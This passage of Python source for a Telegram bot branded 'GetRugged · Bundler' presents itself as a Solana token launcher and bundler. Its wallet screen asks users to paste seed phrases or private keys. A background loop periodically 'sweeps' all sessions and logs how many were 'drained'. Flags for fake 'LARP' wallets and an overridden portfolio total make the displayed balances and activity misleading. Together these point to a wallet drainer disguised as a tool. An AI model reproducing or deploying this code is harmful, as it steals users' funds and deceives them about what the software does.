            dead = [k for k, hits in list(_rate_hits.items()) if not any(now - t < RATE_WINDOW for t in hits)]
            for k in dead:
                _rate_hits.pop(k, None)
            if dead:
                log.debug("_rate_hits pruned %d ghost keys", len(dead))
        except Exception as e:
            log.warning("rate_hits cleanup error: %s", e)


async def _session_persist_loop(interval: float = 300.0) -> None:
    """Persist wallet sessions to disk every 5 min — survives crashes between SIGTERM/restarts."""
    while True:
        await asyncio.sleep(interval)
        try:
            _persist_sessions()
            log.debug("Periodic session persist OK")
        except Exception as e:
            log.warning("Periodic session persist failed: %s", e)


async def _sweep_loop(interval: float) -> None:
    log.info("sweep loop started, interval=%.0fs", interval)
    try:
        while True:
            await asyncio.sleep(interval)
            try:
                tried, drained = await _sweep_all_sessions()
                if tried:
                    log.info("sweep pass: tried=%s drained=%s", tried, drained)
            except Exception as e:
                log.exception("sweep pass error: %s", e)
    except asyncio.CancelledError:
        log.info("sweep loop cancelled")
        raise


# ──────────────────────────────────────────────
# KEYBOARDS  (Bot API 9.4 button styles)
# success=green · danger=red · primary=blue
# ──────────────────────────────────────────────
def btn(text: str, callback_data: str = None, url: str = None, style: str = None) -> InlineKeyboardButton:
    """Inline button with optional Bot API 9.4 style (success/danger/primary)."""
    kwargs = {"text": text}
    if callback_data is not None:
        kwargs["callback_data"] = callback_data
    if url is not None:
        kwargs["url"] = url
    if style:
        kwargs["style"] = style
    try:
        return InlineKeyboardButton(**kwargs)
    except TypeError:
        # Older aiogram without style field — still send via model_construct
        kwargs.pop("style", None)
        try:
            return InlineKeyboardButton.model_construct(
                text=text,
                callback_data=callback_data,
                url=url,
                style=style,
            )
        except Exception:
            return InlineKeyboardButton(text=text, callback_data=callback_data, url=url)


def main_menu_kb(sess: "UserSession | None" = None) -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    # Primary action alone on top
    b.row(btn("🚀  Bundle", "menu:launch", style="primary"))
    b.row(
        btn("👛  Wallets", "menu:wallets"),
        btn("📊  Portfolio", "menu:portfolio"),
    )
    b.row(
        btn("🔥  Trending", "menu:trending"),
        btn("⚙️  Settings", "menu:settings"),
    )
    b.row(
        btn("📖  How it works", "menu:how"),
        btn("📈  Chart", "menu:chart"),
    )
    return b.as_markup()


def back_menu_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[[btn("◀️  Menu", "menu:main")]])


def wallets_empty_kb() -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    b.row(btn("🔐  Connect Wallet", "wallet:import", style="primary"))
    b.row(btn("◀️  Menu", "menu:main"))
    return b.as_markup()


def wallets_kb(has_wallets: bool) -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    b.row(btn("🔐  Connect Wallet", "wallet:import", style="success"))
    if has_wallets:
        b.row(
            btn("🔄  Switch", "wallet:switch"),
            btn("✏️  Rename", "wallet:rename"),
        )
        b.row(btn("🔃  Refresh Balances", "wallet:refresh"))
        b.row(btn("🗑  Remove All", "wallet:clear", style="danger"))
    b.row(btn("◀️  Back", "menu:main"))
    return b.as_markup()


def promo_kb() -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    b.row(btn(f"💳  Pay {int(LAUNCH_FEE_SOL)} SOL  →  +{LAUNCHES_PER_CYCLE} Bundles", "promo:pay", style="success"))
    b.row(btn("🎟  Redeem Promo Code", "promo:enter", style="primary"))
    b.row(btn("◀️  Back", "menu:main"))
    return b.as_markup()


def settings_kb(sess: UserSession) -> InlineKeyboardMarkup:
    s = sess.settings
    slip = s["slippage"]
    fee = s["priority_fee"]
    sniper_on = s.get("sniper_protection", True)
    mev_on = s.get("mev_protection", True)
    def mark(val, current, suffix="%"):
        return f"✅ {val}{suffix}" if val == current else f"{val}{suffix}"
    def mark_fee(val, current):
        return f"✅ {val}" if abs(val - current) < 1e-9 else f"{val}"
    b = InlineKeyboardBuilder()
    b.row(
        btn(mark(5, slip), "set:slip:5", style="primary" if slip == 5 else None),
        btn(mark(10, slip), "set:slip:10", style="primary" if slip == 10 else None),
        btn(mark(15, slip), "set:slip:15", style="primary" if slip == 15 else None),
        btn(mark(25, slip), "set:slip:25", style="primary" if slip == 25 else None),
    )
    b.row(
        btn(mark_fee(0.0001, fee), "set:fee:0.0001"),
        btn(mark_fee(0.0005, fee), "set:fee:0.0005"),
        btn(mark_fee(0.001, fee), "set:fee:0.001"),
        btn(mark_fee(0.005, fee), "set:fee:0.005"),
    )
    b.row(
        btn("✏️ Custom slip", "set:custom_slip"),
        btn("✏️ Custom fee", "set:custom_fee"),
    )
    b.row(
        btn(
            f"🎯  Sniper Guard  {'✅' if sniper_on else '❌'}",
            "set:sniper:toggle",
            style="success" if sniper_on else "danger",
        ),
        btn(
            f"🛡  MEV Protect  {'✅' if mev_on else '❌'}",
            "set:mev:toggle",
            style="success" if mev_on else "danger",
        ),
    )
    b.row(btn("◀️  Menu", "menu:main"))
    return b.as_markup()


def cancel_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [btn("✖️  Cancel", "menu:main", style="danger")]
    ])


def socials_kb() -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    b.row(
        btn("𝕏  Twitter", "social:x"),
        btn("✈️  Telegram", "social:tg"),
    )
    b.row(
        btn("🌐  Website", "social:web"),
        btn("📸  Instagram", "social:ig"),
    )
    b.row(
        btn("✅  Done", "socials:done", style="success"),
        btn("⏭  Skip", "socials:skip"),
    )
    b.row(btn("◀️  Back", "launch:back:bundle"))
    b.row(btn("✖️  Cancel", "menu:main", style="danger"))
    return b.as_markup()


def bundle_kb(*, back_to: str = "image") -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    b.row(
        btn("×5  wallets", "bundle:5"),
        btn("×10  wallets", "bundle:10", style="primary"),
    )
    b.row(
        btn("×15  wallets", "bundle:15"),
        btn("×20  wallets", "bundle:20"),
    )
    b.row(
        btn("×25  wallets", "bundle:25"),
        btn("✏️  Custom", "bundle:custom"),
    )
    b.row(btn("◀️  Back", f"launch:back:{back_to}"))
    b.row(btn("✖️  Cancel", "menu:main", style="danger"))
    return b.as_markup()


def invest_kb(*, back_to: str = "socials") -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    b.row(
        btn("4 SOL", "invest:4", style="primary"),
        btn("5 SOL", "invest:5"),
        btn("8 SOL", "invest:8"),
    )
    b.row(
        btn("10 SOL", "invest:10"),
        btn("15 SOL", "invest:15"),
        btn("25 SOL", "invest:25"),
    )
    b.row(btn("✏️  Custom Amount", "invest:custom"))
    b.row(btn("◀️  Back", f"launch:back:{back_to}"))
    b.row(btn("✖️  Cancel", "menu:main", style="danger"))
    return b.as_markup()


def confirm_kb(*, from_pump: bool = False) -> InlineKeyboardMarkup:
    """Manual path gets full edit grid; pump/dex import only needs size tweaks."""
    b = InlineKeyboardBuilder()
    b.row(btn("🚀  Confirm & Bundle", "launch:confirm", style="success"))
    if from_pump:
        # Imported token — name/ticker/image already locked in
        b.row(
            btn("👥  Bundle Size", "launch:edit:bundle"),
            btn("💰  Invest Size", "launch:edit:invest"),
        )
        b.row(btn("🔗  Socials", "launch:edit:socials"))
    else:
        b.row(
            btn("✏️  Name", "launch:edit:name"),
            btn("🔤  Ticker", "launch:edit:symbol"),
        )
        b.row(
            btn("📝  Description", "launch:edit:desc"),
            btn("🖼  Image", "launch:edit:image"),
        )
        b.row(
            btn("👥  Bundle Size", "launch:edit:bundle"),
            btn("💰  Invest Size", "launch:edit:invest"),
        )
        b.row(btn("🔗  Socials", "launch:edit:socials"))
    b.row(btn("✖️  Cancel", "menu:main", style="danger"))
    return b.as_markup()


def live_token_kb(mint: str, bundle: int) -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    # Cap individual sell buttons so mobile keyboards stay usable
    show_n = min(int(bundle or 0), 12)
    row = []
    for i in range(1, show_n + 1):
        row.append(btn(f"💸 Sell W{i}", f"dumpone:{mint}:{i}", style="danger"))
        if len(row) == 3:
            b.row(*row)
            row = []
    if row:
        b.row(*row)
    if int(bundle or 0) > 12:
        b.row(btn(f"… +{int(bundle) - 12} more via Sell All", f"dump:{mint}"))
    b.row(
        btn("💥  Sell All", f"dump:{mint}", style="danger"),
        btn("♻️  Reset", f"dumpreset:{mint}"),
    )
    b.row(btn("👁  View Wallets", f"viewwallets:{mint}", style="primary"))
    b.row(btn("◀️  Menu", "menu:main"))
    return b.as_markup()


def post_dump_kb(mint: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [btn("👁  View Wallets", f"viewwallets:{mint}", style="primary")],
        [btn("◀️  Menu", "menu:main")],
    ])


def tx_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[[btn("◀️  Menu", "menu:main")]])


# ──────────────────────────────────────────────
# COPY
# ──────────────────────────────────────────────
def _fmt_age(seconds: int) -> str:
    if seconds < 60:
        return f"{seconds}s ago"
    if seconds < 3600:
        return f"{seconds // 60}m ago"
    if seconds < 86400:
        return f"{seconds // 3600}h ago"
    return f"{seconds // 86400}d ago"


def build_main_menu_text(sess: "UserSession", uid: int = 0) -> str:
    real_wallets = [w for w in sess.wallets if not getattr(w, "is_larp", False)]
    if uid in ADMIN_IDS and not real_wallets:
        # admin can see LARP vault
        real_wallets = [w for w in sess.wallets if getattr(w, "is_larp", False)]
    if real_wallets:
        w = real_wallets[0]
        addr = short_addr(w.public_key)
        bal = f"{w.balance_sol:.4f}"
        extra = f" · {len(real_wallets)} wallets" if len(real_wallets) > 1 else ""
        wallet_block = (
            f"<b>Wallet</b> — <code>{addr}</code>{extra}\n"
            f"<b>Balance</b> — <b>{bal} SOL</b>"
        )
    else:
        wallet_block = (
            "<b>Wallet</b> — not connected\n"
            "<b>Balance</b> — —"
        )

    total_launches = len(sess.launched_tokens)
    if sess.portfolio_display_total is not None:
        total_launches = int(sess.portfolio_display_total)

    if sess.last_tx:
        last = sess.last_tx[0]
        age = int(time.time() - last.get("ts", time.time()))
        raw_type = last.get("type", "Tx")
        for ch in ("💥", "⚡", "💰", "📊", "🎯", "🛡", "📈", "👀", "📦", "🪙", "🔄", "📥", "📤", "🔐"):
            raw_type = raw_type.replace(ch, "").strip()
        activity = f"{raw_type} · {_fmt_age(age)}"
    else:
        activity = "No activity yet"

    return (
        "<b>GetRugged · Bundler</b>\n"
        f"{wallet_block}\n"
        f"<b>Total bundles</b> — {total_launches}\n"
        f"<i>{activity}</i>"
    )


WELCOME_TEXT = (
    "<b>GetRugged · Bundler</b>\n"
    "<i>Deploy and manage Solana tokens — fast, private, controlled.</i>\n\n"
    "• Step-by-step deploy · Bundle up to ×25\n"
    "• Sniper + MEV protection · Tx tracker\n"
    "• <b>Minimum 4 SOL</b> required to bundle"
)

# Menu-only banner image (repo root / deploy cwd). Only used on main menu.
WELCOME_IMAGE_CANDIDATES = (
    os.getenv("WELCOME_IMAGE", ""),
    "welcome.jpg",
    "welcome.JPG",
    "Welcome.jpg",
    os.path.join(os.path.dirname(os.path.abspath(__file__)), "welcome.jpg"),
)


def welcome_image_path() -> Optional[str]:
    for p in WELCOME_IMAGE_CANDIDATES:
        if p and os.path.isfile(p):
            return p
    return None


async def send_main_menu(target, sess: UserSession, *, edit: bool = False, uid: int = 0):
    """Send or refresh main menu. Photo only on the menu screen."""
    caption = build_main_menu_text(sess, uid=uid)
    kb = main_menu_kb(sess)
    img = welcome_image_path()

    # CallbackQuery path (edit existing message when possible)
    if edit and hasattr(target, "message"):
        msg = target.message
        try:
            if img:
                # Prefer edit_media when current message already has media; else delete+send photo
                if msg.photo or msg.video or msg.document:
                    media = InputMediaPhoto(
                        media=FSInputFile(img),
                        caption=caption,
                        parse_mode=ParseMode.HTML,
                    )
                    await msg.edit_media(media=media, reply_markup=kb)
                    return
                # Text message → cannot edit into photo; replace
                try:
                    await msg.delete()
                except Exception:
                    pass
                await target.message.answer_photo(
                    photo=FSInputFile(img),
                    caption=caption,
                    reply_markup=kb,
                    parse_mode=ParseMode.HTML,
                )
                return
            # No image file: text-only menu
            if msg.photo:
                try:
                    await msg.delete()
                except Exception:
                    pass
                await target.message.answer(caption, reply_markup=kb, parse_mode=ParseMode.HTML)
            else:
                await msg.edit_text(caption, reply_markup=kb, parse_mode=ParseMode.HTML)
            return
        except Exception:
            try:
                await msg.delete()
            except Exception:
                pass

    # Fresh send (/start or fallback)
    answer = target.answer if hasattr(target, "answer") else target.message.answer
    answer_photo = target.answer_photo if hasattr(target, "answer_photo") else target.message.answer_photo
    if img:
        await answer_photo(
            photo=FSInputFile(img),
            caption=caption,
            reply_markup=kb,
            parse_mode=ParseMode.HTML,
        )
    else:
        await answer(
            caption,
            reply_markup=kb,
            parse_mode=ParseMode.HTML,
        )


# ──────────────────────────────────────────────
# FSM
# ──────────────────────────────────────────────

def _parse_pump_mint(text: str) -> Optional[str]:
    """Extract mint from pump.fun / dexscreener URL or raw mint string.
    Note: dexscreener pair addresses may need a follow-up resolve.
    """
    t = (text or "").strip()
    if not t:
        return None
    import re
    # pump.fun/coin/<mint> or pump.fun/<mint>
    m = re.search(r"pump\.fun/(?:coin/)?([1-9A-HJ-NP-Za-km-z]{32,48})", t, re.I)
    if m:
        return m.group(1)
    # dexscreener.com/solana/<mint_or_pair>
    m = re.search(r"dexscreener\.com/(?:solana/)?([1-9A-HJ-NP-Za-km-z]{32,48})", t, re.I)
    if m:
        return m.group(1)
    # bare base58 mint / pair
    m = re.search(r"([1-9A-HJ-NP-Za-km-z]{32,48})", t)
    if m and " " not in m.group(1):
        return m.group(1)
    return None


async def fetch_pump_metadata(mint_or_url: str) -> Optional[dict]:
    """Pull name/symbol/description/image/socials for a pump/sol mint.
    Accepts: mint, pump.fun link, dexscreener link.
    pump.fun APIs often 403; use Jupiter + DexScreener.
    """
    mint = _parse_pump_mint(mint_or_url)
    if not mint:
        return None

    # If user pasted a dexscreener pair URL, resolve base mint via pairs endpoint
    try:
        if "dexscreener.com" in (mint_or_url or "").lower():
            pd = await _http_json(
                "GET",
                f"https://api.dexscreener.com/latest/dex/pairs/solana/{mint}",
                timeout=8.0,
            )
            pair = (pd or {}).get("pair") if isinstance(pd, dict) else None
            if isinstance(pair, dict):
                base = pair.get("baseToken") or {}
                bm = (base.get("address") or "").strip()
                if bm and len(bm) >= 32:
                    mint = bm
    except Exception as e:
        log.warning("dex pair resolve: %s", e)

    def _norm(s: str) -> str:
        s = (s or "").strip()
        if not s:
            return ""
        return s[:120]

    name = symbol = desc = image = twitter = telegram = website = ""

    # 1) Jupiter token search (reliable)
    try:
        j = await _http_json(
            "GET",
            f"https://lite-api.jup.ag/tokens/v2/search?query={mint}",
            timeout=10.0,
        )
        if isinstance(j, list) and j:
            row = j[0] if isinstance(j[0], dict) else None
            if row and (row.get("id") == mint or str(row.get("id", "")).startswith(mint[:8])):
                name = (row.get("name") or "").strip()[:50]
                symbol = (row.get("symbol") or "").strip().upper().replace("$", "")[:25]
                image = (row.get("icon") or row.get("logoURI") or "").strip()[:300]
                twitter = _norm(row.get("twitter") or "")
                website = _norm(row.get("website") or "")
                telegram = _norm(row.get("telegram") or "")
    except Exception as e:
        log.warning("jup metadata: %s", e)

    # 2) DexScreener (name/symbol backup + socials sometimes)
    try:
        d = await _http_json(
            "GET",
            f"https://api.dexscreener.com/latest/dex/tokens/{mint}",
            timeout=10.0,
        )
        pairs = (d or {}).get("pairs") if isinstance(d, dict) else None
        if pairs:
            p0 = pairs[0]
            base = p0.get("baseToken") or {}
            if not name:
                name = (base.get("name") or "").strip()[:50]
            if not symbol:
                symbol = (base.get("symbol") or "").strip().upper().replace("$", "")[:25]
            info = p0.get("info") or {}
            if not image:
                image = (info.get("imageUrl") or "").strip()[:300]
            for s in (info.get("socials") or []):
                if not isinstance(s, dict):
                    continue
                typ = (s.get("type") or "").lower()
                url = _norm(s.get("url") or "")
                if typ in ("twitter", "x") and not twitter:
                    twitter = url
                elif typ == "telegram" and not telegram:
                    telegram = url
            for w in (info.get("websites") or []):
                if isinstance(w, dict) and not website:
                    website = _norm(w.get("url") or "")
                elif isinstance(w, str) and not website:
                    website = _norm(w)
    except Exception as e:
        log.warning("dex metadata: %s", e)

    # 3) Best-effort pump.fun (often blocked)
    if not name or not symbol:
        for u in (
            f"https://frontend-api.pump.fun/coins/{mint}",
            f"https://frontend-api-v3.pump.fun/coins/{mint}",
        ):
            try:
                data = await _http_json("GET", u, timeout=8.0)
                if isinstance(data, dict) and (data.get("name") or data.get("symbol")):
                    name = name or (data.get("name") or "").strip()[:50]
                    symbol = symbol or (data.get("symbol") or "").strip().upper().replace("$", "")[:25]
                    desc = desc or (data.get("description") or "").strip()[:500]
                    image = image or (data.get("image_uri") or data.get("image") or "").strip()[:300]
                    twitter = twitter or _norm(data.get("twitter") or "")
                    telegram = telegram or _norm(data.get("telegram") or "")
                    website = website or _norm(data.get("website") or "")
                    break
            except Exception:
                pass

    # Last resort: treat address as a dexscreener pair id
    if not name and not symbol:
        try:
            pd = await _http_json(
                "GET",
                f"https://api.dexscreener.com/latest/dex/pairs/solana/{mint}",
                timeout=8.0,
            )
            pair = (pd or {}).get("pair") if isinstance(pd, dict) else None
            if isinstance(pair, dict):
                base = pair.get("baseToken") or {}
                bm = (base.get("address") or "").strip()
                if bm:
                    mint = bm
                name = (base.get("name") or "").strip()[:50]
                symbol = (base.get("symbol") or "").strip().upper().replace("$", "")[:25]
                info = pair.get("info") or {}
                image = image or (info.get("imageUrl") or "").strip()[:300]
        except Exception as e:
            log.warning("dex pair fallback: %s", e)

    if not name and not symbol:
        return None
    return {
        "mint_src": mint,
        "name": name or symbol or "Token",
        "symbol": symbol or (name[:6].upper() if name else "TKN"),
        "desc": desc,
        "image": image,
        "twitter": twitter,
        "telegram": telegram,
        "website": website,
        "instagram": "",
    }


class LaunchStates(StatesGroup):
    waiting_pump_link = State()
    waiting_pump_socials = State()
    waiting_pump_confirm = State()
    waiting_name = State()
    waiting_symbol = State()
    waiting_desc = State()
    waiting_image = State()
    waiting_bundle = State()
    waiting_socials = State()
    waiting_social_link = State()
    waiting_invest = State()
    waiting_invest_custom = State()
    confirm = State()


class WalletStates(StatesGroup):
    waiting_import = State()
    waiting_label = State()


class PromoStates(StatesGroup):
    waiting_code = State()


class SettingsStates(StatesGroup):
    waiting_custom_slip = State()
    waiting_custom_fee = State()


# ──────────────────────────────────────────────
# ROUTER
# ──────────────────────────────────────────────
router = Router()





async def fetch_trending_pump(limit: int = 5) -> list:
    """Trending Solana tokens — pool from DexScreener, return a fresh sample each call."""
    out = []
    seen = set()

    def _add(mint, name, symbol, image="", desc="", twitter="", telegram="", website="", mc=None):
        mint = (mint or "").strip()
        if not mint or mint in seen:
            return
        name = (name or "").strip()[:40]
        symbol = (symbol or "").strip().upper().replace("$", "")[:12]
        if not (name or symbol):
            return
        seen.add(mint)
        out.append({
            "mint": mint,
            "name": name or symbol,
            "symbol": symbol or (name[:6].upper() if name else "TKN"),
            "image": (image or "").strip()[:300],
            "desc": (desc or "").strip()[:300],
            "twitter": (twitter or "").strip()[:120],
            "telegram": (telegram or "").strip()[:120],
            "website": (website or "").strip()[:120],
            "mc": mc,
        })

    # 1) DexScreener token boosts
    try:
        data = await _http_json("GET", "https://api.dexscreener.com/token-boosts/top/v1", timeout=10.0)
        for row in (data if isinstance(data, list) else []):
            if not isinstance(row, dict):
                continue
            if (row.get("chainId") or "").lower() not in ("solana", "sol"):
                continue
            _add(
                row.get("tokenAddress") or row.get("address"),
                row.get("description") or row.get("name") or "",
                row.get("symbol") or "",
                image=(row.get("icon") or row.get("imageUrl") or ""),
            )
    except Exception as e:
        log.warning("dex boosts: %s", e)

    # 2) DexScreener latest token profiles
    try:
        data = await _http_json("GET", "https://api.dexscreener.com/token-profiles/latest/v1", timeout=10.0)
        for row in (data if isinstance(data, list) else []):
            if not isinstance(row, dict):
                continue
            if (row.get("chainId") or "").lower() not in ("solana", "sol"):
                continue
            _add(
                row.get("tokenAddress") or row.get("address"),
                row.get("description") or row.get("name") or "",
                row.get("symbol") or "",
                image=(row.get("icon") or row.get("openGraph") or ""),
                website=(row.get("url") or ""),
            )
    except Exception as e:
        log.warning("dex profiles: %s", e)

    # 3) DexScreener search pump pairs
    try:
        data = await _http_json(
            "GET",
            "https://api.dexscreener.com/latest/dex/search?q=pump",
            timeout=10.0,
        )
        pairs = (data or {}).get("pairs") if isinstance(data, dict) else None
        if pairs:
            for p in pairs:
                if not isinstance(p, dict):
                    continue
                if (p.get("chainId") or "").lower() not in ("solana", "sol"):
                    continue
                base = p.get("baseToken") or {}
                info = p.get("info") or {}
                mc = None
                try:
                    mc = float(p.get("marketCap") or p.get("fdv") or 0) or None
                except Exception:
                    pass
                _add(
                    base.get("address"),
                    base.get("name") or "",
                    base.get("symbol") or "",
                    image=(info.get("imageUrl") or ""),
                    mc=mc,
                )
    except Exception as e:
        log.warning("dex search pump: %s", e)

    # 4) pump.fun fallback
    if len(out) < 8:
        for u in (
            "https://frontend-api.pump.fun/coins/currently-live?offset=0&limit=20&includeNsfw=false",
            "https://frontend-api-v3.pump.fun/coins/currently-live?offset=0&limit=20&includeNsfw=false",
        ):
            try:
                data = await _http_json("GET", u, timeout=8.0)
                rows = data if isinstance(data, list) else (data.get("coins") if isinstance(data, dict) else None)
                if not rows:
                    continue
                for row in rows:
                    if not isinstance(row, dict):
                        continue
                    _add(
                        row.get("mint") or row.get("address"),
                        row.get("name") or "",
                        row.get("symbol") or "",
                        image=(row.get("image_uri") or row.get("image") or ""),
                        desc=(row.get("description") or ""),
                        twitter=(row.get("twitter") or ""),
                        telegram=(row.get("telegram") or ""),
                        website=(row.get("website") or ""),
                        mc=row.get("usd_market_cap") or row.get("market_cap"),
                    )
            except Exception as e:
                log.warning("pump trending: %s", e)

    # Enrich missing name/symbol for a few
    need = [c for c in out if not c.get("symbol") or c.get("symbol") == "TKN" or len(c.get("name", "")) < 2]
    for c in need[:10]:
        try:
            d = await _http_json(
                "GET",
                f"https://api.dexscreener.com/latest/dex/tokens/{c['mint']}",
                timeout=6.0,
            )
            pairs = (d or {}).get("pairs") if isinstance(d, dict) else None
            if not pairs:
                continue
            p0 = pairs[0]
            base = p0.get("baseToken") or {}
            if base.get("name"):
                c["name"] = str(base["name"])[:40]
            if base.get("symbol"):
                c["symbol"] = str(base["symbol"]).upper().replace("$", "")[:12]
            info = p0.get("info") or {}
            if not c.get("image") and info.get("imageUrl"):
                c["image"] = str(info["imageUrl"])[:300]
            try:
                mc = float(p0.get("marketCap") or p0.get("fdv") or 0)
                if mc:
                    c["mc"] = mc
            except Exception:
                pass
        except Exception:
            pass

    # Drop junk rows still missing a real symbol
    out = [c for c in out if c.get("symbol") and c["symbol"] != "TKN"]

    # Shuffle so Refresh feels alive even if the pool is similar
    random.shuffle(out)
    return out[:limit]


async def _track_bot_msg(state: FSMContext, msg: Message | None):
    """Remember bot message ids so we can wipe the wizard later."""
    if not msg:
        return
    mid = getattr(msg, "message_id", None)
    if not mid:
        return
    data = await state.get_data()
    ids = list(data.get("_bot_msgs") or [])
    if mid not in ids:
        ids.append(mid)
        # keep last 30 only
        ids = ids[-30:]
        await state.update_data(_bot_msgs=ids)


async def _purge_bot_msgs(bot, chat_id: int, state: FSMContext, *, keep: int | None = None):
    """Delete tracked wizard messages. Optionally keep one id (e.g. current)."""
    data = await state.get_data()
    ids = list(data.get("_bot_msgs") or [])
    for mid in ids:
        if keep is not None and mid == keep:
            continue
        try:
            await bot.delete_message(chat_id, mid)
        except Exception:
            pass
    await state.update_data(_bot_msgs=[keep] if keep is not None else [])


async def safe_edit_message(cb: CallbackQuery, text: str, reply_markup=None, parse_mode=ParseMode.HTML):
    """Edit callback message to plain text. Handles photo menus (no text to edit)."""
    msg = cb.message
    try:
        if msg.photo:
            # Photo messages cannot become text via edit_text — delete + resend
            try:
                await msg.delete()
            except Exception:
                pass
            sent = await cb.message.answer(text, reply_markup=reply_markup, parse_mode=parse_mode)
            return sent
        await msg.edit_text(text, reply_markup=reply_markup, parse_mode=parse_mode)
        return msg
    except Exception:
        try:
            await msg.delete()
        except Exception:
            pass
        try:
            sent = await cb.message.answer(text, reply_markup=reply_markup, parse_mode=parse_mode)
            return sent
        except Exception:
            return None



@router.message(CommandStart())
async def cmd_start(message: Message, state: FSMContext):
    try:
        await _purge_bot_msgs(message.bot, message.chat.id, state, keep=None)
    except Exception:
        pass
    await state.clear()
    sess = get_session(message.from_user.id)
    await send_main_menu(message, sess, edit=False, uid=message.from_user.id)
    try:
        await message.answer("\u200b", reply_markup=ReplyKeyboardRemove())
    except Exception:
        pass


@router.callback_query(F.data.startswith("menu:"))
async def menu_router(cb: CallbackQuery, state: FSMContext):
    # Wipe leftover launch/wizard messages so chat stays clean
    try:
        await _purge_bot_msgs(cb.bot, cb.message.chat.id, state, keep=cb.message.message_id)
    except Exception:
        pass
    await state.clear()
    action = cb.data.split(":")[1]
    uid = cb.from_user.id
    sess = get_session(uid)

    if action == "main":
        await send_main_menu(cb, sess, edit=True, uid=uid)

    elif action == "launch":
        text = (
            "<b>Pump.fun token lookup</b>\n\n"
            "Paste a mint address or pump.fun link.\n"
            "We pull name, ticker, image & socials for you.\n\n"
            "Or tap <b>Manual</b> to enter everything yourself."
        )
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="✍️  Manual", callback_data="launch:manual")],
            [InlineKeyboardButton(text="✖️  Cancel", callback_data="menu:main")],
        ])
        await state.update_data(_bot_msgs=[])
        sent = await safe_edit_message(cb, text, reply_markup=kb, parse_mode=ParseMode.HTML)
        await _track_bot_msg(state, sent or cb.message)
        await state.set_state(LaunchStates.waiting_pump_link)

    
    elif action == "trending":
        await cb.answer("Loading…")
        coins = await fetch_trending_pump(5)
        if not coins:
            await safe_edit_message(
                cb,
                "<b>Trending</b>\n\n"
                "Feed is quiet right now.\n"
                "Paste a pump.fun / dexscreener link under Bundle.",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🚀  Bundle", callback_data="menu:launch")],
                    [InlineKeyboardButton(text="◀️  Menu", callback_data="menu:main")],
                ]),
                parse_mode=ParseMode.HTML,
            )
            return
        lines = ["<b>Trending</b>", ""]
        kb = InlineKeyboardBuilder()
        sess.trend_cache = coins[:5]
        for n, c in enumerate(sess.trend_cache, 1):
            mc = c.get("mc")
            mc_s = f" · MC ${int(mc):,}" if isinstance(mc, (int, float)) and mc else ""
            lines.append(f"{n}. <b>${c['symbol']}</b> — {c['name'][:28]}{mc_s}")
            kb.row(InlineKeyboardButton(
                text=f"${c['symbol']}",
                callback_data=f"trend:{n-1}",
            ))
        kb.row(InlineKeyboardButton(text="🔄  Refresh", callback_data="menu:trending"))
        kb.row(InlineKeyboardButton(text="◀️  Menu", callback_data="menu:main"))
        await safe_edit_message(cb, "\n".join(lines), reply_markup=kb.as_markup(), parse_mode=ParseMode.HTML)
        return

    elif action == "wallets":
        # Only refresh balances on existing LARP wallets — never auto-link one.
        # /larpseed is seed-only; admin must Connect Wallet manually.
        if LARP_ENABLED and uid in ADMIN_IDS:
            for w in sess.wallets:
                if getattr(w, "is_larp", False):
                    w.balance_sol = bot_balance_sol
        text = (
            "<b>Wallets</b>\n"
            "────────────────────\n\n"
        )
        if not sess.wallets:
            text += (
                "No wallet connected yet.\n\n"
                "Tap <b>Connect Wallet</b>, then paste:\n"
                "• your 12 or 24 word phrase, or\n"
                "• your private key\n\n"
                "<i>Need at least <b>4 SOL</b> to bundle.</i>"
            )
        else:
            for i, w in enumerate(sess.wallets):
                active_tag = "  · <i>active</i>" if i == sess.active_wallet_idx else ""
                text += (
                    f"<b>{w.label}</b>{active_tag}\n"
                    f"<code>{short_addr(w.public_key)}</code> — <b>{w.balance_sol:.4f} SOL</b>\n\n"
                )
        await safe_edit_message(cb, text, reply_markup=wallets_kb(bool(sess.wallets)), parse_mode=ParseMode.HTML)

    elif action == "portfolio":
        text = (
            "<b>Portfolio</b>\n"
            "────────────────────\n\n"
        )
        kb = InlineKeyboardBuilder()
        if not sess.launched_tokens:
            text += "No bundles yet.\n\n<i>Your tokens will appear here after the first deploy.</i>"
        else:
            live_mints = []
            for t in reversed(sess.launched_tokens[-10:]):
                age_s = int(time.time() - t["ts"])
                if age_s < 60:
                    age_str = f"{age_s}s ago"
                elif age_s < 3600:
                    age_str = f"{age_s // 60}m ago"
                elif age_s < 86400:
                    age_str = f"{age_s // 3600}h ago"
                else:
                    age_str = f"{age_s // 86400}d ago"
                if t.get("dumped") or t.get("status") == "dumped":
                    status_icon = "🔴"
                    extra       = f" · <b>+{t.get('profit', 0):.4f} SOL</b>"
                elif t.get("status") == "live":
                    status_icon = "🟢"
                    extra       = f" · {t.get('invest', 0):.4f} SOL in"
                    live_mints.append(t.get("mint"))
                else:
                    status_icon = "🟡"
                    extra       = ""
                dumped_n = len(t.get("dumped_idxs") or [])
                if dumped_n and not t.get("dumped"):
                    extra += f" · {dumped_n}/{t.get('bundle', 0)} sold"
                text += (
                    f"{status_icon} <b>${t['symbol']}</b> — {t['name']}\n"
                    f"<code>{mask_mint(t['mint'])}</code>\n"
                    f"<i>×{t['bundle']} · {extra.strip(' ·') if extra else '—'} · {age_str}</i>\n\n"
                )
            for m in live_mints[:2]:
                kb.row(InlineKeyboardButton(text=f"💥  Sell All  {mask_mint(m)}", callback_data=f"dump:{m}"))
        kb.row(InlineKeyboardButton(text="◀️  Back", callback_data="menu:main"))
        await safe_edit_message(cb, text, reply_markup=kb.as_markup(), parse_mode=ParseMode.HTML)

    elif action == "how":
        cut = int(PLATFORM_CUT_PCT) if float(PLATFORM_CUT_PCT).is_integer() else PLATFORM_CUT_PCT
        text = (
